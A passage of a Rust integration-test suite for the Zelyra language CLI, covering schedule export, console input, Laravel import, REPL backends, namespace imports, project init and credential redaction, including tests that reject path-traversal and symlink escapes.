        String::from_utf8_lossy(&exported.stderr)
    );
    assert!(exported.stdout.is_empty());
    let cron_file = fs::read_to_string(deploy_dir.join("zelyra.cron")).unwrap();
    assert!(cron_file.contains("CRON_TZ=Europe/Berlin\n0 8 * * 1-5"));
    assert!(String::from_utf8_lossy(&exported.stderr).contains("did not install or enable"));

    let overwrite = run(&[
        "schedule",
        "export",
        path.to_str().unwrap(),
        "--output",
        "deploy/zelyra.cron",
    ]);
    assert!(!overwrite.status.success());
    assert_eq!(
        fs::read_to_string(deploy_dir.join("zelyra.cron")).unwrap(),
        cron_file
    );
    let escape = run(&[
        "schedule",
        "export",
        path.to_str().unwrap(),
        "--output",
        "../outside.cron",
    ]);
    assert!(!escape.status.success());
    assert!(String::from_utf8_lossy(&escape.stderr).contains("E-TASK-004"));

    fs::remove_dir_all(directory).unwrap();
}

#[cfg(unix)]
#[test]
fn schedule_export_rejects_symlinked_output_directories_outside_project() {
    let (directory, path) = temporary_project_source(
        "schedule-output-symlink",
        "command c { handler: run_c }\nschedule s { command: c cron: \"0 0 * * *\" }\nfn run_c() {}\nfn main() {}\n",
    );
    let outside = temporary_directory("schedule-export-outside");
    fs::create_dir_all(&outside).unwrap();
    std::os::unix::fs::symlink(&outside, directory.join("linked"))
        .expect("test should create an output-directory symlink");
    let result = run(&[
        "schedule",
        "export",
        path.to_str().unwrap(),
        "--output",
        "linked/schedules.cron",
    ]);
    assert!(!result.status.success());
    assert!(String::from_utf8_lossy(&result.stderr).contains("outside the project"));
    assert!(!outside.join("schedules.cron").exists());
    fs::remove_dir_all(directory).unwrap();
    fs::remove_dir_all(outside).unwrap();
}

fn temporary_directory(name: &str) -> PathBuf {
    std::env::temp_dir().join(format!(
        "zelyra-machine-interface-{}-{}-{}",
        std::process::id(),
        name,
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ))
}

fn assert_generated_database_module(directory: &Path) {
    let entry = directory.join("main.zyl");
    let source = fs::read_to_string(&entry).unwrap();
    assert!(source.starts_with("import \"src/database.zyl\" as storage\n"));
    assert!(!source.contains("database main"));
    assert_eq!(
        fs::read_to_string(directory.join("src/database.zyl"))
            .unwrap()
            .trim(),
        "database main {\n    engine: mariadb\n}"
    );
    let check = run(&["check", entry.to_str().unwrap()]);
    assert!(
        check.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&check.stdout),
        String::from_utf8_lossy(&check.stderr)
    );
}

fn free_test_port() -> String {
    TcpListener::bind(("127.0.0.1", 0))
        .expect("a test port should be available")
        .local_addr()
        .expect("test listener should have an address")
        .port()
        .to_string()
}

#[test]
fn run_reads_console_input_and_handles_eof_and_capability_denial() {
    let directory = temporary_directory("console-input");
    fs::create_dir_all(&directory).unwrap();
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"console-input\"\nversion = \"0.2.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = true\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();
    let source = directory.join("main.zyl");
    fs::copy(example("console_input.zyl"), &source).unwrap();

    let run_with_input = |input: Option<&[u8]>| {
        let mut child = Command::new(binary())
            .args(["run", source.to_str().unwrap()])
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("Zelyra process should start");
        if let Some(input) = input {
            child
                .stdin
                .take()
                .unwrap()
                .write_all(input)
                .expect("test input should be written");
        } else {
            drop(child.stdin.take());
        }
        child.wait_with_output().unwrap()
    };

    let output = run_with_input(Some(b"2026-09-20\r\n"));
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(output.stdout, b"Datum: Eingegeben: 2026-09-20\n");
    assert!(output.stderr.is_empty());

    let empty_line = run_with_input(Some(b"\n"));
    assert!(empty_line.status.success());
    assert_eq!(empty_line.stdout, b"Datum: Eingegeben: \n");
    assert!(empty_line.stderr.is_empty());

    let eof = run_with_input(None);
    assert!(eof.status.success());
    assert_eq!(eof.stdout, b"Datum: Keine Eingabe.\n");
    assert!(eof.stderr.is_empty());

    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"console-input\"\nversion = \"0.2.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = false\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();
    let denied = run_with_input(None);
    assert!(!denied.status.success());
    assert!(denied.stdout.is_empty());
    let stderr = String::from_utf8_lossy(&denied.stderr);
    assert!(stderr.contains("E-CAP-001"), "unexpected stderr: {stderr}");
    assert!(stderr.contains("Console"), "unexpected stderr: {stderr}");

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn laravel_generation_requires_an_explicit_supported_selection() {
    let directory = temporary_directory("laravel-selection-required");
    fs::create_dir_all(&directory).unwrap();
    let source = directory.join("source-is-not-read-before-selection");
    let output_directory = directory.join("generated");
    let output = Command::new(binary())
        .args([
            "import",
            "laravel",
            "generate",
            source.to_str().unwrap(),
            "--output",
            output_directory.to_str().unwrap(),
        ])
        .output()
        .expect("Laravel importer should report the missing selection");
    assert_eq!(output.status.code(), Some(2));
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stderr.contains("requires an explicit selection") && stderr.contains("--all-supported"),
        "unexpected stderr: {stderr}"
    );
    assert!(!output_directory.exists());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn generated_laravel_identity_package_is_reusable_from_a_separate_project() {
    let directory = temporary_directory("laravel-identity-package-reuse");
    let source = directory.join("laravel-source");
    let generated = directory.join("generated");
    let consumer = directory.join("consumer");
    fs::create_dir_all(source.join("routes")).unwrap();
    fs::create_dir_all(source.join("app/Http/Controllers")).unwrap();
    fs::create_dir_all(source.join("database/migrations")).unwrap();
    fs::create_dir_all(source.join("resources/views/auth")).unwrap();
    fs::write(
        source.join("routes/web.php"),
        "<?php\nRoute::get('/login', [AuthController::class, 'showLogin']);\nRoute::post('/login', [AuthController::class, 'login']);\n",
    )
    .unwrap();
    fs::write(
        source.join("app/Http/Controllers/AuthController.php"),
        "<?php\nclass AuthController { public function showLogin() { return view('auth.login'); } public function login() { return null; } }\n",
    )
    .unwrap();
    fs::write(
        source.join("resources/views/auth/login.blade.php"),
        "<form method=\"post\"><input name=\"email\"><input name=\"password\"></form>",
    )
    .unwrap();
    fs::write(
        source.join("database/migrations/2026_01_01_000000_create_users_table.php"),
        "<?php\nSchema::create('users', function (Blueprint $table) { $table->id(); $table->string('name'); $table->string('email')->unique(); $table->string('password'); $table->rememberToken(); $table->timestamps(); });\n",
    )
    .unwrap();

    let generated = Command::new(binary())
        .args([
            "import",
            "laravel",
            "generate",
            source.to_str().unwrap(),
            "--output",
            generated.to_str().unwrap(),
            "--all-supported",
        ])
        .output()
        .expect("Laravel import should generate a native project scaffold");
    assert!(
        generated.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&generated.stdout),
        String::from_utf8_lossy(&generated.stderr)
    );
    assert!(directory
        .join("generated/packages/imported_identity/zelyra.toml")
        .is_file());

    fs::create_dir_all(consumer.join("packages")).unwrap();
    copy_directory(
        &directory.join("generated/packages/imported_identity"),
        &consumer.join("packages/imported_identity"),
    );
    fs::write(
        consumer.join("main.zyl"),
        "import \"pkg:identity\" as identity\n\nfn main() {}\n",
    )
    .unwrap();
    fs::write(
        consumer.join("zelyra.toml"),
        "[project]\nname = \"identity_consumer\"\nlanguage = \"0.1\"\n\n[package]\nname = \"identity_consumer\"\nversion = \"0.1.0\"\nentry = \"main.zyl\"\n\n[dependencies.identity]\npath = \"packages/imported_identity\"\nversion = \"^0.1.0\"\n",
    )
    .unwrap();

    for (arguments, label) in [
        (
            vec!["package", "lock", "main.zyl", "--update"],
            "package lock",
        ),
        (vec!["check", "main.zyl"], "consumer compiler check"),
    ] {
        let result = Command::new(binary())
            .current_dir(&consumer)
            .args(arguments)
            .output()
            .unwrap_or_else(|_| panic!("{label} should execute"));
        assert!(
            result.status.success(),
            "{label} failed: {}",
            String::from_utf8_lossy(&result.stderr)
        );
    }
    let routes = Command::new(binary())
        .current_dir(&consumer)
        .args(["routes", "main.zyl", "--format=json"])
        .output()
        .expect("consumer routes should be listed");
    assert!(
        routes.status.success(),
        "{}",
        String::from_utf8_lossy(&routes.stderr)
    );
    let routes: serde_json::Value = serde_json::from_slice(&routes.stdout).unwrap();
    let routes = routes["routes"].as_array().unwrap();
    assert_eq!(routes.len(), 5);
    assert!(routes.iter().any(|route| route["path"] == "/login"));
    assert!(routes
        .iter()
        .any(|route| route["path"] == "/account/sessions"));

    fs::remove_dir_all(directory).unwrap();
}

fn copy_directory(source: &Path, destination: &Path) {
    fs::create_dir_all(destination).unwrap();
    for entry in fs::read_dir(source).unwrap() {
        let entry = entry.unwrap();
        let target = destination.join(entry.file_name());
        if entry.file_type().unwrap().is_dir() {
            copy_directory(&entry.path(), &target);
        } else {
            fs::copy(entry.path(), target).unwrap();
        }
    }
}

#[test]
fn language_console_keeps_bindings_and_recovers_after_runtime_errors_in_piped_input() {
    let (directory, source) = temporary_project_source("language-console-repl", "fn main() {}\n");
    let mut child = Command::new(binary())
        .args(["console", source.to_str().unwrap(), "--sandbox"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("language console should start");
    child
        .stdin
        .take()
        .unwrap()
        .write_all(b"x = 10\ny = 20\nx + y\n1 / 0\n\"weiter\"\n")
        .expect("REPL inputs should be written");
    let output = child.wait_with_output().unwrap();
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&output.stdout),
        "=> 30\n=> \"weiter\"\n"
    );
    assert!(String::from_utf8_lossy(&output.stderr).contains("division by zero"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn language_console_bytecode_backend_keeps_bindings_and_recovers_after_errors() {
    let (directory, source) =
        temporary_project_source("language-console-backend", "fn main() {}\n");
    let mut child = Command::new(binary())
        .args(["console", source.to_str().unwrap(), "--backend", "bytecode"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("language console should start the bytecode backend");
    child
        .stdin
        .take()
        .unwrap()
        .write_all(b"x = 10\ny = 20\nx + y\n1 / 0\n\"weiter\"\n")
        .expect("REPL inputs should be written");
    let output = child.wait_with_output().unwrap();
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&output.stdout),
        "=> 30\n=> \"weiter\"\n"
    );
    assert!(String::from_utf8_lossy(&output.stderr).contains("division by zero"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn standard_layout_namespaces_resolve_and_remain_opt_in() {
    let directory = temporary_directory("standard-layout-namespaces");
    for path in ["schema", "domain/sales", "routes", "public", "assets"] {
        fs::create_dir_all(directory.join(path)).unwrap();
    }
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"namespace-test\"\nlayout = \"standard\"\n",
    )
    .unwrap();
    fs::write(
        directory.join("main.zyl"),
        "import \"domain::sales::actions\" as sales\nfn main() { print(sales::greeting()) }\n",
    )
    .unwrap();
    fs::write(
        directory.join("domain/sales/actions.zyl"),
        "pub fn greeting() -> String { return \"namespaces work\" }\n",
    )
    .unwrap();
    let entry = directory.join("main.zyl");
    let checked = Command::new(binary())
        .args(["check", entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        checked.status.success(),
        "{}",
        String::from_utf8_lossy(&checked.stderr)
    );
    let run = Command::new(binary())
        .args(["run", entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&run.stdout).trim(),
        "namespaces work"
    );

    fs::write(
        &entry,
        "import \"domain::..::outside\" as outside\nfn main() {}\n",
    )
    .unwrap();
    let traversal = Command::new(binary())
        .args(["check", entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!traversal.status.success());
    assert!(String::from_utf8_lossy(&traversal.stderr)
        .contains("invalid standard-layout namespace import"));

    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;

        let outside = temporary_directory("standard-layout-namespace-outside");
        fs::create_dir_all(&outside).unwrap();
        fs::write(
            outside.join("actions.zyl"),
            "pub fn greeting() -> String { return \"outside\" }\n",
        )
        .unwrap();
        symlink(&outside, directory.join("domain/external")).unwrap();
        fs::write(
            &entry,
            "import \"domain::external::actions\" as external\nfn main() {}\n",
        )
        .unwrap();
        let escaped = Command::new(binary())
            .args(["check", entry.to_str().unwrap()])
            .output()
            .unwrap();
        assert!(!escaped.status.success());
        assert!(String::from_utf8_lossy(&escaped.stderr).contains("E-MOD-004"));
        fs::remove_dir_all(outside).unwrap();
    }

    let legacy = temporary_directory("legacy-layout-namespace");
    fs::create_dir_all(legacy.join("domain/sales")).unwrap();
    fs::write(legacy.join("zelyra.toml"), "[project]\nname = \"legacy\"\n").unwrap();
    fs::write(
        legacy.join("main.zyl"),
        "import \"domain::sales::actions\" as sales\nfn main() {}\n",
    )
    .unwrap();
    fs::write(
        legacy.join("domain/sales/actions.zyl"),
        "pub fn greeting() -> String { return \"unreachable\" }\n",
    )
    .unwrap();
    let legacy_entry = legacy.join("main.zyl");
    let rejected = Command::new(binary())
        .args(["check", legacy_entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!rejected.status.success());
    assert!(String::from_utf8_lossy(&rejected.stderr)
        .contains("namespace imports require `[project].layout = \"standard\"`"));
    fs::remove_dir_all(directory).unwrap();
    fs::remove_dir_all(legacy).unwrap();
}

#[test]
fn digits_in_words_example_handles_signed_ints_and_unicode_output() {
    let directory = temporary_directory("digits-in-words");
    fs::create_dir_all(&directory).unwrap();
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"digits-in-words\"\nversion = \"0.2.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = true\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();
    let source = directory.join("main.zyl");
    fs::copy(example("digits_in_words.zyl"), &source).unwrap();

    let run_with_input = |input: &[u8]| {
        let mut child = Command::new(binary())
            .args(["run", source.to_str().unwrap()])
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("Zelyra process should start");
        child
            .stdin
            .take()
            .unwrap()
            .write_all(input)
            .expect("test input should be written");
        child.wait_with_output().unwrap()
    };

    for (input, expected) in [
        (b"124\n".as_slice(), "Zahl: Eins-Zwei-Vier\n"),
        (b"0\n".as_slice(), "Zahl: Null\n"),
        (b"-124\n".as_slice(), "Zahl: Minus-Eins-Zwei-Vier\n"),
        (b"5\n".as_slice(), "Zahl: Fünf\n"),
        (
            b"-9223372036854775808\n".as_slice(),
            "Zahl: Minus-Neun-Zwei-Zwei-Drei-Drei-Sieben-Zwei-Null-Drei-Sechs-Acht-Fünf-Vier-Sieben-Sieben-Fünf-Acht-Null-Acht\n",
        ),
        (
            b"9223372036854775807\n".as_slice(),
            "Zahl: Neun-Zwei-Zwei-Drei-Drei-Sieben-Zwei-Null-Drei-Sechs-Acht-Fünf-Vier-Sieben-Sieben-Fünf-Acht-Null-Sieben\n",
        ),
    ] {
        let output = run_with_input(input);
        assert!(
            output.status.success(),
            "input {input:?} failed: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(String::from_utf8(output.stdout).unwrap(), expected);
        assert!(output.stderr.is_empty());
    }

    let invalid = run_with_input(b"not a number\n");
    assert!(!invalid.status.success());
    assert!(String::from_utf8_lossy(&invalid.stderr).contains("json_decode received invalid JSON"));

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn valid_check_json_is_a_stable_machine_document() {
    let path = example("fibonacci.zyl");
    let first = run(&["check", path.to_str().unwrap(), "--format=json"]);
    let second = run(&["check", path.to_str().unwrap(), "--format=json"]);
    assert!(
        first.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&first.stdout),
        String::from_utf8_lossy(&first.stderr)
    );
    assert!(second.status.success());
    assert_eq!(first.stderr, second.stderr);
    assert_eq!(first.stdout, second.stdout);
    assert!(first.stderr.is_empty());
    let document: serde_json::Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(document["schema_version"], "1");
    assert_eq!(document["command"], "check");
    assert_eq!(document["success"], true);
    assert_eq!(document["diagnostics"].as_array().unwrap().len(), 0);
}

#[test]
fn customer_order_acceptance_example_is_valid() {
    let output = run(&["check", example("customer_orders.zyl").to_str().unwrap()]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(output.stderr.is_empty());
}

#[test]
fn server_pdf_mail_outbox_example_checks_with_project_grants() {
    let path = example("pdf_mail_outbox/main.zyl");
    let output = run(&["check", path.to_str().unwrap()]);
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(String::from_utf8_lossy(&output.stdout).contains("ok:"));
}

#[test]
fn language_107_reference_example_checks_and_runs() {
    let path = example("language_1_0_7/main.zyl");
    let check = run(&["check", path.to_str().unwrap()]);
    assert!(
        check.status.success(),
        "{}",
        String::from_utf8_lossy(&check.stderr)
    );
    let execution = run(&["run", path.to_str().unwrap()]);
    assert!(
        execution.status.success(),
        "{}",
        String::from_utf8_lossy(&execution.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&execution.stdout)
            .lines()
            .collect::<Vec<_>>(),
        ["Paid", "1", "sale", "2", "6", "52", "Berlin", "Paid order"]
    );
}

#[test]
fn mutable_array_example_checks_and_runs() {
    let path = example("mutable_arrays/main.zyl");
    let check = run(&["check", path.to_str().unwrap()]);
    assert!(
        check.status.success(),
        "{}",
        String::from_utf8_lossy(&check.stderr)
    );

    let execution = run(&["run", path.to_str().unwrap()]);
    assert!(
        execution.status.success(),
        "{}",
        String::from_utf8_lossy(&execution.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&execution.stdout)
            .lines()
            .collect::<Vec<_>>(),
        ["5", "9", "2", "Some(12)"]
    );
}

#[test]
fn assertion_builtin_has_the_same_result_on_ast_mir_and_bytecode() {
    let source = r#"
fn main() {
    assert(true, "successful assertion")
    print("PASS assertion")
}
"#;
    let (directory, path) = temporary_project_source("assertion-backends", source);
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&["run", path.to_str().unwrap(), "--backend", backend]);
        assert!(
            output.status.success(),
            "backend {backend} failed: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(
            String::from_utf8_lossy(&output.stdout).trim(),
            "PASS assertion"
        );
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn algorithm_workbench_examples_run_on_all_backends_with_expected_outputs() {
    let path = example("algorithms/main.zyl");
    let check = run(&["check", path.to_str().unwrap()]);
    assert!(
        check.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&check.stdout),
        String::from_utf8_lossy(&check.stderr)
    );
    let expected = [
        "PASS insertion sort: empty, single item, duplicates and negative values",
        "PASS linear search: empty, first, duplicate and missing values",
        "PASS array-backed stack: LIFO order and empty pop",
        "PASS bounded recursion: factorial base cases, valid input and rejected bounds",
        "PASS bottom-up Fibonacci: base cases, bounded work and invalid inputs",
        "PASS all algorithm examples",
    ];
    for backend in ["ast", "mir", "bytecode"] {
        let execution = run(&["run", path.to_str().unwrap(), "--backend", backend]);
        assert!(
            execution.status.success(),
            "backend {backend} failed; stdout: {}\nstderr: {}",
            String::from_utf8_lossy(&execution.stdout),
            String::from_utf8_lossy(&execution.stderr)
        );
        assert_eq!(
            String::from_utf8_lossy(&execution.stdout)
                .lines()
                .collect::<Vec<_>>(),
            expected,
            "backend {backend} output differs"
        );
        assert!(
            execution.stderr.is_empty(),
            "backend {backend} wrote stderr"
        );
    }
}

#[test]
fn help_lists_the_route_inventory_command_and_syntax() {
    let output = run(&["--help"]);
    assert!(output.status.success());
    let help = String::from_utf8_lossy(&output.stderr);
    assert!(help.contains("zelyra routes <entry.zyl> [--format human|json]"));
    assert!(help.contains("lists declared pages, APIs, and generated resource routes"));
}

#[test]
fn command_help_explains_options_without_running_the_command() {
    let fmt = run(&["fmt", "--help"]);
    assert!(fmt.status.success());
    let fmt_help = String::from_utf8_lossy(&fmt.stdout);
    assert!(fmt_help.contains("zelyra fmt <datei.zyl> [--check]"));
    assert!(fmt_help.contains("schreibt nichts"));

    let init = run(&["init", "--help"]);
    assert!(init.status.success());
    let init_help = String::from_utf8_lossy(&init.stdout);
    assert!(init_help.contains("zelyra init [ordner] [Optionen]"));
    assert!(init_help.contains("--template minimal|mariadb-crud|mariadb-auth|mariadb-business"));

    let database = run(&["db", "plan", "--help"]);
    assert!(database.status.success());
    assert!(String::from_utf8_lossy(&database.stdout).contains("zelyra db plan <datei.zyl>"));
    let database_apply = run(&["db", "apply", "--help"]);
    assert!(database_apply.status.success());
    let database_apply_help = String::from_utf8_lossy(&database_apply.stdout);
    assert!(database_apply_help.contains("--phase expand|backfill|contract"));
    assert!(database_apply_help.contains("--confirm-contract"));

    let database_group = run(&["db", "--help"]);
    assert!(database_group.status.success());
    let database_help = String::from_utf8_lossy(&database_group.stdout);
    assert!(database_help.contains("ZELYRA_DATABASE_<NAME>_URL"));
    assert!(database_help.contains("DATABASE_URL"));

    let package = run(&["package", "--help"]);
    assert!(package.status.success());
    let package_help = String::from_utf8_lossy(&package.stdout);
    assert!(package_help.contains("cache clean [--apply]"));
    assert!(package_help.contains("update --plan <datei.toml>"));
    assert!(package_help.contains("verify --dependencies"));
    assert!(package_help.contains("Statischen Index"));
}

#[test]
fn noninteractive_init_creates_private_project_environment_without_overwriting_files() {
    let root = std::env::temp_dir().join(format!(
        "zelyra-init-no-db-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let path = root.join("learning-app");
    let output = Command::new(binary())
        .args([
            "init",
            path.to_str().unwrap(),
            "--no-db",
            "--non-interactive",
        ])
        .env_remove("DATABASE_URL")
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .expect("zelyra init should run");
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    for file in [
        "main.zyl",
        ".env",
        ".env.example",
        ".gitignore",
        "README.md",
    ] {
        assert!(path.join(file).is_file(), "missing generated {file}");
    }
    let example = fs::read_to_string(path.join(".env.example")).unwrap();
    assert!(example.contains("<user>:<password>"));
    let ignored = fs::read_to_string(path.join(".gitignore")).unwrap();
    assert!(ignored.lines().any(|line| line.trim() == ".env"));
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(
            fs::metadata(path.join(".env"))
                .unwrap()
                .permissions()
                .mode()
                & 0o777,
            0o600
        );
    }

    fs::remove_dir_all(&root).unwrap();
}

#[test]
fn noninteractive_database_init_encodes_credentials_and_never_prints_the_password() {
    let root = std::env::temp_dir().join(format!(
        "zelyra-init-db-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let path = root.join("accounts");
    let secret = "p@ss:/? #word";
    let output = Command::new(binary())
        .args([
            "init",
            path.to_str().unwrap(),
            "--db",
            "postgres",
            "--non-interactive",
        ])
        .env("ZELYRA_DB_HOST", "127.0.0.1")
        .env("ZELYRA_DB_NAME", "accounts")
        .env("ZELYRA_DB_USER", "app user")
        .env("ZELYRA_DB_PASSWORD", secret)
        .env_remove("DATABASE_URL")
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .expect("zelyra init should run");
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(!stdout.contains(secret));
    assert!(!stderr.contains(secret));
    let env_file = fs::read_to_string(path.join(".env")).unwrap();
    assert!(env_file.contains("app%20user:p%40ss%3A%2F%3F%20%23word@127.0.0.1:5432/accounts"));
    let example = fs::read_to_string(path.join(".env.example")).unwrap();
    assert!(!example.contains(secret));
    assert!(example.contains("<user>:<password>@<host>:<port>/<database>"));
    let source = fs::read_to_string(path.join("main.zyl")).unwrap();
    assert!(source.starts_with("database main {\n    engine: postgres\n}"));
    let config = fs::read_to_string(path.join("zelyra.toml")).unwrap();
    assert!(config.contains("[database.main]\nengine = \"postgres\""));

    fs::remove_dir_all(&root).unwrap();
}

#[test]
fn dotenv_is_loaded_from_project_root_when_run_inside_a_subdirectory_and_process_wins() {
    let root = std::env::temp_dir().join(format!(
        "zelyra-dotenv-subdirectory-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let nested = root.join("src");
    fs::create_dir_all(&nested).unwrap();
    fs::write(
        root.join("zelyra.toml"),
        "[project]\nname = \"dotenv-test\"\n\n[capabilities]\nenvironment = true\n",
    )
    .unwrap();
    fs::write(root.join(".env"), "APP_FLAG=\"local value # kept\"\n").unwrap();
    fs::write(
        root.join("main.zyl"),
        "fn main() uses Environment {\n    print(env(\"APP_FLAG\"))\n}\n",
    )
    .unwrap();

    let local = Command::new(binary())
        .current_dir(&nested)
        .args(["run", "../main.zyl"])
        .env_remove("APP_FLAG")
        .output()
        .expect("project should run with .env config");
    assert!(
        local.status.success(),
        "{}",
        String::from_utf8_lossy(&local.stderr)
    );
    assert!(String::from_utf8_lossy(&local.stdout).contains("local value # kept"));

    let overridden = Command::new(binary())
        .current_dir(&nested)
        .args(["run", "../main.zyl"])
        .env("APP_FLAG", "process value")
        .output()
        .expect("project should run with process config");
    assert!(overridden.status.success());
    let stdout = String::from_utf8_lossy(&overridden.stdout);
    assert!(stdout.contains("process value"));
    assert!(!stdout.contains("local value"));

    fs::remove_dir_all(root).unwrap();
}

#[test]
fn database_tests_never_fall_back_to_the_application_database_url() {
    let root = std::env::temp_dir().join(format!(
        "zelyra-test-db-isolation-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    fs::create_dir_all(&root).unwrap();
    let listener = TcpListener::bind(("127.0.0.1", 0)).unwrap();
    listener.set_nonblocking(true).unwrap();
    let port = listener.local_addr().unwrap().port();
    fs::write(
        root.join("zelyra.toml"),
        "[project]\nname = \"test-db-isolation\"\n\n[capabilities]\ndatabase = true\n",
    )
    .unwrap();
    fs::write(
        root.join(".env"),
        format!(
            "DATABASE_URL=mariadb://application:must-not-connect@127.0.0.1:{port}/production\n"
        ),
    )
    .unwrap();
    fs::write(
        root.join("main.zyl"),
        "database main { engine: mariadb }\ntest \"uses an explicitly separate test database\" uses Database(read) {\n    value = sql<Int> { SELECT 1 }\n    assert_eq(value, 1)\n}\n",
    )
    .unwrap();

    let output = Command::new(binary())
        .args(["test", root.join("main.zyl").to_str().unwrap()])
        .env_remove("DATABASE_URL")
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .env_remove("ZELYRA_TEST_DATABASE_URL")
        .output()
        .expect("Zelyra test command should run");
    assert!(!output.status.success());
    assert!(matches!(
        listener.accept(),
        Err(error) if error.kind() == std::io::ErrorKind::WouldBlock
    ));
    assert!(!String::from_utf8_lossy(&output.stdout).contains("must-not-connect"));
    assert!(!String::from_utf8_lossy(&output.stderr).contains("must-not-connect"));

    fs::remove_dir_all(root).unwrap();
}

#[test]
fn init_preserves_existing_project_files_and_db_check_is_read_only_and_redacts_credentials() {
    let root = std::env::temp_dir().join(format!(
        "zelyra-init-preserve-db-check-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    fs::create_dir_all(&root).unwrap();
    let main = "database main { engine: mariadb }\nfn main() {}\n";
    fs::write(root.join("main.zyl"), main).unwrap();
    fs::write(root.join(".env"), "APP_FLAG=existing\n").unwrap();
    fs::write(root.join("README.md"), "keep this README\n").unwrap();
    let init = Command::new(binary())
        .args([
            "init",
            root.to_str().unwrap(),
            "--no-db",
            "--non-interactive",
        ])
        .output()
        .expect("zelyra init should run");
    assert!(init.status.success());
    assert_eq!(fs::read_to_string(root.join("main.zyl")).unwrap(), main);
    assert_eq!(
        fs::read_to_string(root.join(".env")).unwrap(),
        "APP_FLAG=existing\n"
    );
    assert_eq!(
        fs::read_to_string(root.join("README.md")).unwrap(),
        "keep this README\n"
    );

    let env_path = root.join(".env");
    let before = fs::read(&env_path).unwrap();
    let check = Command::new(binary())
        .args(["db", "check", root.join("main.zyl").to_str().unwrap()])
        .env(
            "DATABASE_URL",
            "mariadb://secret-user:top-secret@127.0.0.1:1/nonexistent",
        )
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .expect("read-only db check should run");
    assert!(!check.status.success());
    let stderr = String::from_utf8_lossy(&check.stderr);
    assert!(
        stderr.contains("server unreachable") || stderr.contains("connection failed"),
        "{stderr}"
    );
    assert!(!stderr.contains("top-secret"));
    assert!(!stderr.contains("secret-user"));
    assert_eq!(fs::read(env_path).unwrap(), before);

